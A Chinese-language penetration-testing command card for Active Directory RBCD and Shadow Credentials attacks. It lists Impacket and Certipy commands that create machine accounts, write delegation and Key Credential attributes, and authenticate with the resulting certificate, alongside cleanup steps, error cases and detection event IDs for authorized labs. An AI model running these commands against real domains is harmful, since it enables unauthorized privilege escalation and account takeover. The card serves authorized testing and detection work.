# RBCD 与 Shadow Credentials 命令（R-WIN-22）

- 服务：Active Directory 基于资源的约束委派（RBCD）与 Key Credential（Shadow Credentials）对象操作 ｜ 端口：389/636/tcp（LDAP/LDAPS）、88/tcp+udp（Kerberos）、445/tcp（SMB）、135/tcp（RPC） ｜ 动作：枚举委派关系、检查目标对象 ACL、在授权靶场测试 RBCD 写入/清理与 Key Credential 查询 ｜ 工具：`impacket-findDelegation`、`impacket-rbcd`、`impacket-addcomputer`、`impacket-dacledit`、`certipy-ad`、`Get-ADComputer` ｜ 适用系统与版本：Kali Linux Impacket v0.13.1、Certipy v5.1.0；Windows PowerShell 7.4.15 + ActiveDirectory 模块 ｜ 前提：仅限书面授权的 AD 靶场；测试账户对目标对象具有所需写权限或委派操作已获批准；LDAP/Kerberos 可达 ｜ 占位符：`<DC>`、`<DOMAIN>`、`<USER>`、`<PASSWORD>`、`<NTHASH>`、`<TARGET_ACCOUNT>`、`<ATTACK_ACCOUNT>`、`<COMPUTER_NAME>`、`<COMPUTER_PASSWORD>`、`<OBJECT_DN>`、`<PFX_FILE>` ｜ 证据状态：文档核对

## 委派关系枚举与前置检查

`impacket-findDelegation '<DOMAIN>/<USER>:<PASSWORD>' -dc-ip <DC>`
条件：已获授权域账户，需要枚举非约束/约束/基于资源委派配置时使用。
作用：通过 LDAP 查找 `msDS-AllowedToActOnBehalfOfOtherIdentity`、`msDS-AllowedToDelegateTo` 与相关委派标志。
`impacket-findDelegation '<DOMAIN>/<USER>:<PASSWORD>' -dc-ip <DC> -target-domain <DOMAIN>`
条件：需要核对指定域范围委派关系时使用。
作用：将查询限定到目标域；如发生跨域引用需确认授权范围。
`Get-ADComputer -Identity '<TARGET_ACCOUNT>' -Properties msDS-AllowedToActOnBehalfOfOtherIdentity,msDS-AllowedToDelegateTo,userAccountControl`
条件：需要从 PowerShell 查看目标计算机对象的 RBCD 属性和账户控制标志时使用。
作用：读取目标对象的 RBCD 描述符和委派属性；普通账户可能无权限读取某些属性。
`impacket-dacledit '<DOMAIN>/<USER>:<PASSWORD>' -dc-ip <DC> -target-dn '<OBJECT_DN>' -principal '<ATTACK_ACCOUNT>' -action read`
条件：在授权靶场中需要检查谁对目标对象拥有 `WriteDacl`/`GenericAll` 等权限时使用。
作用：只读解析目标 DACL；若仅为验证 RBCD 前置条件，优先使用 `read` 以免误修改权限。

## RBCD 写入、清理与票据测试

`impacket-addcomputer '<DOMAIN>/<USER>:<PASSWORD>' -dc-ip <DC> -computer-name '<COMPUTER_NAME>' -computer-pass '<COMPUTER_PASSWORD>'`
条件：已获授权测试域，验证机器账户创建权限或准备测试委派主体时使用。
作用：在目录中创建测试机器账户；记录创建对象并确保测试后清理。
`impacket-rbcd '<DOMAIN>/<USER>:<PASSWORD>' -dc-ip <DC> -delegate-to '<TARGET_ACCOUNT>' -delegate-from '<ATTACK_ACCOUNT>' -action write`
条件：已获书面授权，测试账户具备目标对象写入权限且确认 RBCD 测试范围时使用。
作用：把 `<ATTACK_ACCOUNT>` 写入目标对象的 `msDS-AllowedToActOnBehalfOfOtherIdentity`；该动作会修改目录对象，必须记录基线与回滚。
`impacket-rbcd '<DOMAIN>/<USER>:<PASSWORD>' -dc-ip <DC> -delegate-to '<TARGET_ACCOUNT>' -action read`
条件：需要核对 RBCD 属性当前值和确认是否成功写入/清理时使用。
作用：读取目标对象的 RBCD 授权主体信息，不修改目录。
`impacket-rbcd '<DOMAIN>/<USER>:<PASSWORD>' -dc-ip <DC> -delegate-to '<TARGET_ACCOUNT>' -delegate-from '<ATTACK_ACCOUNT>' -action remove`
条件：授权测试完成且已确认写入内容后使用。
作用：移除测试写入的 RBCD 主体；清理后再次使用 `read` 核对。
`impacket-rbcd '<DOMAIN>/<USER>:<PASSWORD>' -dc-ip <DC> -delegate-to '<TARGET_ACCOUNT>' -action flush`
条件：仅当确认该对象 RBCD 字段完全由本次测试产生时使用。
作用：清空目标对象的 `msDS-AllowedToActOnBehalfOfOtherIdentity`；执行前必须保存当前值。

## Shadow Credentials 与证书联动

`certipy-ad shadow list -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -dc-ip <DC> -account '<TARGET_ACCOUNT>'`
条件：已获授权域账户，需要检查目标账户 Key Credential 属性时使用。
作用：列出目标的 `msDS-KeyCredentialLink` 信息；不修改目录。
`certipy-ad shadow add -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -dc-ip <DC> -account '<TARGET_ACCOUNT>'`
条件：仅在书面授权的 AD 靶场，且测试账户具备目标对象 Key Credential 写入权限时使用。
作用：为测试目标添加 Key Credential 并生成授权测试文件；操作前记录对象属性并在完成后清理。
`certipy-ad shadow clear -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -dc-ip <DC> -account '<TARGET_ACCOUNT>'`
条件：确认目标对象的 Key Credential 仅由本次测试添加时使用。
作用：清除目标的 `msDS-KeyCredentialLink`；先执行 `list` 并保存原值以便恢复。
`certipy-ad auth -pfx '<PFX_FILE>' -dc-ip <DC>`
条件：已取得授权测试 PFX，需要核对 Shadow Credentials 或证书认证流程时使用。
作用：以证书认证换取测试票据并验证访问范围；PFX 口令不要写入明文日志。

## 本机测量与判读说明

本机 WSL Kali 已核对 Impacket v0.13.1 `findDelegation.py`、`rbcd.py`、`addcomputer.py` 的 `-h` 输出：`rbcd.py` 支持 `-delegate-to`、`-delegate-from`、`-action {read,write,remove,flush}`、`-use-ldaps`；`addcomputer.py` 支持 `-computer-name`、`-computer-pass`、`-method {SAMR,LDAPS}`、`-delete` 等。`certipy-ad` v5.1.0 已核对 `shadow {list,add,remove,clear,info,auto}`、`auth -pfx` 等帮助。Windows 本机 `Get-ADComputer` 命令存在并显示语法，非域环境无法实际查询委派属性。本卡不含真实域对象；RBCD/Shadow 写入和清理必须在离线授权靶场进行并保留前后对照。

## 预期输出与失败分支

- `LDAP_INSUFFICIENT_RIGHTS`、`insufficient access rights` 或 `Access is denied`：测试账户没有目标对象写权限；核对 DACL 与授权范围，不要扩大范围。
- `objectClass`、`no such object` 或目标属性不存在：`<TARGET_ACCOUNT>` DN 错误或对象类型不支持 RBCD；核对区分名与对象类型。
- `impacket-addcomputer` 报 `rpc_s_access_denied`：机器账户创建被 `ms-DS-MachineAccountQuota` 或委派权限限制。
- `KRB_AP_ERR_MODIFIED`、`KDC_ERR_...`：票据主体/SPN/时间偏差或委派配置未生效；清理后重测前核对系统时间与 Kerberos 缓存。
- `certipy-ad shadow add` 报 `Certificate not found`、权限冲突或 LDAP 签名错误：先尝试 `list`、切换 LDAPS、核对账户权限；不要反复写入导致属性污染。
- 清理失败：记录原始属性值和失败事件，停止继续修改并交由授权管理员按基线恢复。

## 对应检测观测

- 目录对象：5136（`msDS-AllowedToActOnBehalfOfOtherIdentity` 或 `msDS-KeyCredentialLink` 属性修改）、4662（对象访问/写属性）、4670（权限修改）；这些属性变更通常应在变更管理中有明确工单。
- 账户与认证：异常机器账户创建（4720/4722/4724/4728 等视情况），新生成的 4624/4768/4769 以及证书/Key Credential 认证事件；关注目标对象与测试主体之间的关联。
- 网络：389/636/tcp LDAP 修改请求、88/tcp+udp KDC 票据流量以及 445/tcp/135/tcp 辅助访问；短时间大量 LDAP 写入或 Key Credential 变更属于高关注行为。
- 端点：`rbcd.py`、`addcomputer.py`、`certipy-ad` 进程命令行、PowerShell 脚本块日志和目录修改审计；测试结束核对属性是否已恢复原值。

## 来源与许可

- Impacket v0.13.1（Kali Linux 本机安装）：`findDelegation.py`、`rbcd.py`、`addcomputer.py -h` 输出核对（2026-12-23）。
- Certipy v5.1.0（WSL Kali 本机安装）：`shadow -h`、`auth -h` 输出核对（2026-12-23）；Shadow Credentials 机制参考 Certipy 项目文档与 Microsoft AD Key Credential 文档。
- Microsoft Active Directory `msDS-AllowedToActOnBehalfOfOtherIdentity`、`msDS-KeyCredentialLink` 与目录服务审计事件文档；非域 PowerShell 限制已核对。
- 相关导航：[Windows 横向命令卡](README.md) ｜ [ACL 查询](ACL查询.md) ｜ [ADCS 命令](ADCS命令.md) ｜ [Kerberos 攻击命令](Kerberos攻击命令.md) ｜ [横向检测映射](../../检测映射.md) ｜ [RED-HANDOFF](../../../../../../RED-HANDOFF.md)
- 许可：Impacket 按其 BSD 风格许可；Certipy 按其项目许可；Microsoft 文档按 CC BY 4.0；本卡仅用于已授权测试与防御验证。
